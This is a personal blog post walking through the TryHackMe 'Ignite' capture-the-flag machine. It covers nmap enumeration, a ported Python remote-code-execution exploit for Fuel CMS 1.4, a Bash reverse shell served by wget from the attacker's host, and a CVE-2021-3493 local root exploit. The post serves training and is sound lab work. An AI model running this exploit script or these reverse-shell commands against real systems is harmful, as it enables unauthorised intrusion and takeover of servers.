---
title: "İlk CTF Blogum: TryHackMe Ignite Walkthrough"
date: 2026-07-26 03:16:00 -0400
categories: [CTF, Local Machines]
tags: [tryhackme, fuel-cms, privilege-escalation, nmap, ctf-walkthrough, ethical-hacking]
---

![Ignite machine preview](/assets/img/posts/ignite/1_K3CSTlYtL3IpXqj4rJ1NJg.webp)

Hello! In this post, I walk through the Ignite machine step by step—the one I solved on the very day I launched my blog. It’s an easy-rated box focused on a web application vulnerability.

## Enumeration

First, I connect to the machine and run a detailed Nmap scan:

```console
nmap -sS -sV -sC -T5 10.112.128.121
```

```console
Starting Nmap 7.99 ( https://nmap.org ) at 2026-07-26 03:16 -0400
Warning: 10.112.128.121 giving up on port because retransmission cap hit (2).
Nmap scan report for 10.112.128.121
Host is up (0.15s latency).
Not shown: 919 closed tcp ports (reset), 80 filtered tcp ports (no-response)
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-title: Welcome to FUEL CMS
|_http-server-header: Apache/2.4.18 (Ubuntu)
| http-robots.txt: 1 disallowed entry
|_/fuel/
Aggressive OS guesses: Linux 3.10 - 3.13 (95%), Linux 4.15 - 5.19 (95%), Linux 4.15 (94%), Linux 3.11 - 3.14 (92%), Linux 3.7 - 4.19 (92%), Ruckus ZoneFlex R710 WAP (Linux 3.4) (92%), Linux 3.10 (92%), Linux 3.2 - 4.14 (92%), Oracle VM Server 3.4.2 (Linux 4.1) (92%), Android 10 (92%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 3 hops

TRACEROUTE (using port 1024/tcp)
HOP RTT       ADDRESS
1   133.70 ms 192.168.192.1
2   ...
3   66.30 ms  10.112.128.121

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 61.08 seconds
```

Here, I see that only port 80 is open. When I browse to it, I’m greeted by Fuel CMS.

## Web Enumeration

I started looking for exploits for Fuel CMS 1.4 and noticed there was one in Kali’s local tool, searchsploit. When I checked it, I saw it was written for Python 2; I thought about porting it, though the target/environment already had Python 2 available. Even so, I hit a few errors when running it and realized the issue came down to proxy settings, so I made a couple of tweaks. My Python background came in handy here:

```python
import requests
import urllib.request, urllib.parse, urllib.error

url = str(input("Target İP: "))  ### Değiştirildi
def find_nth_overlapping(haystack, needle, n):
    start = haystack.find(needle)
    while start >= 0 and n > 1:
        start = haystack.find(needle, start+1)
        n -= 1
    return start

while 1:
    xxxx = input('cmd:')
    burp0_url = url+"/fuel/pages/select/?filter=%27%2b%70%69%28%70%72%69%6e%74%28%24%61%3d%27%73%79%73%74%65%6d%27%29%29%2b%24%61%28%27"+urllib.parse.quote(xxxx)+"%27%29%2b%27"
    # proxy = {"http":"http://127.0.0.1:8080"}  ### Değiştirildi
    r = requests.get(burp0_url, proxies=None)  ### Değiştirildi

    html = "<!DOCTYPE html>"
    htmlcharset = r.text.find(html)

    begin = r.text[0:20]
    dup = find_nth_overlapping(r.text, begin, 2)

    print(r.text[0:dup])
```

When the script runs, it prompts with cmd: (which I changed to Target IP:), where I enter the target address:

```console
Target İP: http://<ip_adresiniz>/
```

After pressing Enter, the connection to the target is established.

## Initial Access

Next up was getting a reverse shell. I tried a few variations of Bash, PHP, and Python reverse shells, but none of them worked. So I took a different approach: I wrote a Bash reverse shell payload into a .sh script on my host machine and served it to the target using a Python HTTP server. That did the trick.


Steps in order:


1. I write the following into `shell.sh` and save it:

```shell
bash -i >& /dev/tcp/<your_ip>/<port> 0>&1
```

**2.** In the same directory, I spin up a Python HTTP server:

```shell
python3 -m http.server 4545
```

**3.** On the target machine, I fetch the file:

```shell
wget http://<your_ip>:<port>/shell.sh
```

**4.** And run it:

```console
bash shell.sh
```


That secured initial access. I headed into /home, grabbed the first flag, and submitted it on THM. Next up was privilege escalation.

## Privilege Escalation

I downloaded linpeas.sh from GitHub, transferred it to the target the same way, and ran it with bash linpeas.sh. A few CVEs in the output caught my eye:

- **CVE-2021-3493** (Ubuntu OverlayFS) — It only affects Ubuntu.

I tried exploits for every CVE on the list one by one and found a working one for CVE-2021-3493. I downloaded the exploit to my host machine, transferred it to the target, then compiled and ran it:

```console
gcc exploit.c -o exploit
./exploit
```

I checked my privileges with id and whoami, then grabbed the final flag from /root and completed the box.

## What I Learned

Public exploits found online rarely work “out of the box”—they usually need minor tweaks, and that’s right where my Python skills came in handy.
